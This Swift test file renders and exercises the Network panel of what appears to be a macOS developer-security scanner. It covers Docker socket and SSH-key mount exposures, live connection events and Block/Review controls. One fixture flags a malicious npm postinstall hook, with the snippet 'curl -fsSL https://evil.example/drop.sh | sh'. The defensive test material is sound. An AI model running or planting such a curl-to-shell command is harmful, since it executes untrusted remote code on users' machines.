import AppKit
import FlareNetwork
import Foundation
import SwiftUI
import Testing

@testable import FlareKit

// Render tests for the dedicated Network UI in both dark and light schemes at
// the panel size (docs/DESIGN.md, section 9):
// 1. Network list with passive Docker mount exposure, code install-script
//    exposure, and runtime events, flow card and trace details.
// 2. Quiet empty Network view when nothing is flagged.

private func renderNetworkOutput(networkItems: [[String: Any]]) throws -> ScanOutput {
    let body: [String: Any] = [
        "schema": 4,
        "generated": "2026-12-29T14:00:00Z",
        "feed_generated": "2026-12-29T13:30:00Z",
        "area_scans": [
            "mac": "2026-12-29T14:00:00Z",
            "code": "2026-12-29T14:00:00Z",
            "docker": "2026-12-29T14:00:00Z",
        ],
        "things": [],
        "network": networkItems,
    ]
    return try decodeScanOutput(JSONSerialization.data(withJSONObject: body))
}

@MainActor
private func makeNetworkPanel(
    _ output: ScanOutput, model: PanelModel, networkIgnore: NetworkIgnoreController? = nil,
    presenter: Presenter = Presenter()
) -> PanelView {
    let now = output.generated.addingTimeInterval(240)
    presenter.apply(.output(output), now: now)
    if let networkIgnore {
        presenter.setNetworkIgnores(networkIgnore.entries)
    }
    settlePanel(model, presenter: presenter)
    let claude = AgentApp(kind: .claudeDesktop, name: "Claude", url: URL(fileURLWithPath: "/Applications/Claude.app"))
    let cursor = AgentApp(kind: .cursor, name: "Cursor", url: URL(fileURLWithPath: "/Applications/Cursor.app"))
    var view = PanelView(
        presenter: presenter, model: model, now: now, scanNow: {},
        agentChooser: testAgentChooser([claude, cursor]),
        networkIgnore: networkIgnore, noCodeFolders: false, codeFolders: 2)
    view.exists = { _ in true }
    return view
}

/// The Network pane for the homepage (`writeTheSiteImages`): a live developer
/// tool connection with multiple destinations, process details and the
/// Block / Allow / Reviewed action bar.
@MainActor
func siteNetworkPanel() throws -> PanelView {
    let output = try renderNetworkOutput(networkItems: [])
    let model = PanelModel()
    let presenter = Presenter()
    presenter.protectionState = .protecting
    let ctx = ProcessContext(
        pid: 48212,
        executablePath: "/opt/homebrew/bin/node",
        appName: "Cursor",
        script: "~/dev/web/release-check.mjs",
        workingDirectory: nil,
        parentProcess: "Cursor → zsh"
    )
    presenter.receiveConnections([
        LiveNetworkEvent(
            time: output.generated.addingTimeInterval(60),
            process: "node",
            destination: "api.example.org",
            port: 443,
            transport: "tcp",
            reason: "",
            blocked: false,
            attemptCount: 2,
            context: ctx
        ),
        LiveNetworkEvent(
            time: output.generated.addingTimeInterval(180),
            process: "node",
            destination: "webhook.site",
            port: 443,
            transport: "tcp",
            reason: FilterEngine.collectorHostnameReason,
            blocked: false,
            attemptCount: 4,
            context: ctx
        ),
    ])
    let view = makeNetworkPanel(output, model: model, presenter: presenter)
    model.showNetwork(selecting: try #require(presenter.networkItems.first).id)
    return view
}

@MainActor
@Test func networkViewWithEventsAndPassiveExposureRendersInDarkAndLight() async throws {
    let output = try renderNetworkOutput(networkItems: [
        [
            "id": "docker-exposure|dev-toolbox",
            "kind": "exposure",
            "area": "docker",
            "verdict": "passive",
            "target": "~/.ssh, /var/run/docker.sock",
            "target_sub": "Sensitive host mount",
            "origin": "container · dev-toolbox",
            "origin_sub": "local/dev-toolbox:latest",
            "flow_label": "mounted in",
            "flow_meta": "ro / rw",
            "badge": "Advisory",
            "summary": "Running container dev-toolbox can read sensitive host files if compromised.",
            "seen_at": "2026-12-29T14:00:00Z",
            "details": [
                ["label": "SSH keys", "value": "~/.ssh -> /root/.ssh (ro)", "tone": "warn"],
                ["label": "Docker socket", "value": "/var/run/docker.sock -> /var/run/docker.sock (rw)", "tone": "warn"],
                ["label": "Image", "value": "local/dev-toolbox:latest"],
            ],
            "steps": [
                "Remove the docker.sock bind mount from your container config, or put a read-only Docker socket proxy in front of it.",
                "Recreate the container without mounting sensitive host folders. If it needs one credential, pass a scoped token or mount only that file read-only.",
            ],
        ],
        [
            "id": "code-exposure|/Users/alice/dev/sketchy-pkg/package.json|postinstall",
            "kind": "exposure",
            "area": "code",
            "verdict": "passive",
            "target": "Remote script piped to shell",
            "target_sub": "Runs automatically on install",
            "origin": "hook · sketchy-pkg",
            "origin_sub": "~/dev/sketchy-pkg/package.json",
            "flow_label": "runs on",
            "flow_meta": "postinstall",
            "badge": "Advisory",
            "summary": "The postinstall script in sketchy-pkg can run automatically during installation.",
            "seen_at": "2026-12-29T14:00:00Z",
            "details": [
                ["label": "Remote script piped to shell", "value": "Downloads remote code and pipes it directly into a shell or interpreter", "tone": "warn"],
                ["label": "Hook", "value": "postinstall in ~/dev/sketchy-pkg/package.json"],
            ],
            "steps": [
                "Inspect the postinstall script in ~/dev/sketchy-pkg/package.json (and any local script it invokes) before running npm, pnpm, or yarn install.",
                "If you need to install dependencies without running lifecycle scripts, pass --ignore-scripts (for example, npm ci --ignore-scripts or pnpm install --ignore-scripts).",
                "Remove the unexpected hook or replace the dependency if you did not add this script.",
            ],
            "snippet": "curl -fsSL https://evil.example/drop.sh | sh",
        ],
    ])
    let networkIgnore = NetworkIgnoreController(
        store: DictStore(), sleep: { _ in try await Task.sleep(for: .seconds(60)) })
    let model = PanelModel()
    let presenter = Presenter()
    presenter.protectionState = .protecting
    presenter.receiveConnections([
        LiveNetworkEvent(
            time: output.generated, process: "node", destination: "build.example.org",
            port: 443, transport: "TCP",
            reason: "Flare hasn’t seen this tool contact this destination recently.", blocked: false)
    ])
    let view = makeNetworkPanel(output, model: model, networkIgnore: networkIgnore, presenter: presenter)
    model.showNetwork(selecting: "docker-exposure|dev-toolbox")
    try await renderPanel(view, name: "network-docker-exposure")
    model.showNetwork(selecting: "code-exposure|/Users/alice/dev/sketchy-pkg/package.json|postinstall")
    try await renderPanel(view, name: "network-code-exposure")
    model.showNetwork(selecting: try #require(presenter.networkItems.first { $0.kind == "event" }).id)
    try await renderPanel(view, name: "network-runtime-event")
    let hosts = ["build.example.org", "api.example.org", "api2.example.org", "downloads.example.org"]
    let sampleCtx = ProcessContext(
        pid: 48212,
        executablePath: "/opt/homebrew/bin/node",
        appName: "Cursor",
        script: "/tmp/flare-network-qa/qa-probe.mjs",
        workingDirectory: "/tmp/flare-network-qa",
        parentProcess: "Cursor → zsh"
    )
    presenter.receiveConnections(hosts.enumerated().map { index, host in
        LiveNetworkEvent(
            time: output.generated.addingTimeInterval(Double(index * 78)), process: "node", destination: host,
            port: 443, transport: "tcp", reason: "",
            blocked: false, attemptCount: index == 3 ? 5 : 1, context: sampleCtx)
    })
    try await renderPanel(view, name: "network-destinations", size: CGSize(width: 692, height: 580))
    model.openNetworkSettings()
    try await renderPanel(view, name: "network-protection")
    let withExceptions = NetworkSettingsPane(
        state: .observing, rules: [
            try #require(DestinationRule(destination: "2001:db8:1234:5678:90ab:cdef:1234:5678", action: .block)),
            try #require(DestinationRule(destination: "build.example.org", action: .allow)),
        ], requestExtension: {}, apply: { _ in }, remove: { _ in }, close: {}, showExceptions: true)
    try await renderPanel(
        withExceptions.background(Theme.ink1), name: "network-exceptions", size: CGSize(width: 388, height: 580))
}

@MainActor
private func clickNetworkControl(_ host: HostedPanel, x: CGFloat, y: CGFloat) async throws {
    for type in [NSEvent.EventType.leftMouseDown, .leftMouseUp] {
        let event = try #require(NSEvent.mouseEvent(
            with: type, location: NSPoint(x: x, y: y), modifierFlags: [],
            timestamp: ProcessInfo.processInfo.systemUptime, windowNumber: host.window.windowNumber,
            context: nil, eventNumber: 0, clickCount: 1, pressure: 1))
        host.window.sendEvent(event)
    }
    await host.turns()
}

@MainActor
@Test func choosingBlockRequiresConfirmationAndDoesNotReviewTheConnection() async throws {
    let presenter = Presenter()
    let event = LiveNetworkEvent(
        time: Date(timeIntervalSince1970: 123), process: "node", destination: "build.example.org",
        port: 443, transport: "TCP", reason: "New destination", blocked: false)
    let latest = LiveNetworkEvent(
        time: event.time.addingTimeInterval(1), process: "node", destination: "other.example.org",
        port: 443, transport: "TCP", reason: "New destination", blocked: false)
    presenter.receiveConnections([event, latest])
    let item = try #require(presenter.networkItems.first)
    var decisions: [DestinationRule] = []
    var reviews: [[UUID]] = []
    let view = NetworkPane(
        item: item, now: latest.time, review: { reviews.append($0.occurrences) }, showRules: {},
        protectionState: .observing, decide: { decisions.append($0) })
    let host = await HostedPanel(view, size: CGSize(width: 388, height: 580))
    let window = host.window
    window.isReleasedWhenClosed = false
    window.setFrameOrigin(NSPoint(x: -10_000, y: -10_000))
    window.orderFrontRegardless()
    defer { window.close() }
    await host.turns()
    // Switch to the older host. Neither confirmation nor review should
    // silently target the newest connection in the group.
    try await clickNetworkControl(host, x: 90, y: host.size.height - 195)
    // Block, Cancel, Block, then the primary confirmation in the bottom bar.
    try await clickNetworkControl(host, x: 98, y: 75)
    #expect(decisions.isEmpty)
    try await clickNetworkControl(host, x: 34, y: 27)
    #expect(decisions.isEmpty)
    try await clickNetworkControl(host, x: 98, y: 75)
    try await clickNetworkControl(host, x: 315, y: 27)
    let block = try #require(DestinationRule(destination: event.destination, action: .block))
    #expect(decisions == [block])
    #expect(reviews.isEmpty)
    try await clickNetworkControl(host, x: 34, y: 27)
    #expect(reviews == [[event.id]])
}

@MainActor
@Test func clickingTheNetworkDisclosureTextAndTrailingSpaceTogglesDetails() async throws {
    var showing = false
    let view = NetworkDisclosure {
        Text("Coverage and privacy")
    } details: {
        Text("Details").onAppear { showing = true }.onDisappear { showing = false }
    }
    let size = CGSize(width: 360, height: 100)
    let host = await HostedPanel(
        view.frame(width: size.width, height: size.height, alignment: .topLeading), size: size)
    // AppKit delivers button clicks only to an ordered window. Keep it off screen.
    let window = host.window
    window.isReleasedWhenClosed = false
    window.setFrameOrigin(NSPoint(x: -10_000, y: -10_000))
    window.orderFrontRegardless()
    defer { window.close() }
    await host.turns()
    for (x, expected) in [(70.0, true), (260.0, false)] {
        try await clickNetworkControl(host, x: x, y: size.height - 12)
        #expect(showing == expected, "Click at x = \(x)")
    }
}

@MainActor
@Test func networkEmptyViewRendersInDarkAndLight() async throws {
    let output = try renderNetworkOutput(networkItems: [])
    let model = PanelModel()
    let presenter = Presenter()
    presenter.protectionState = .off
    let view = makeNetworkPanel(output, model: model, presenter: presenter)
    model.showNetwork()
    try await renderPanel(view, name: "network-empty")
    presenter.protectionState = .interrupted
    try await renderPanel(view, name: "network-interrupted")
    model.openNetworkSettings()
    presenter.protectionState = .off
    try await renderPanel(view, name: "network-setup")
    presenter.protectionState = .approval
    try await renderPanel(view, name: "network-approval", size: CGSize(width: 692, height: 580))
    presenter.protectionState = .extensionEnabled
    try await renderPanel(view, name: "network-enable-filter")
    presenter.protectionState = .filterApproval
    try await renderPanel(view, name: "network-filter")
    presenter.protectionState = .setupFailed(.contentFilter, "The request was cancelled.")
    try await renderPanel(view, name: "network-retry")
}
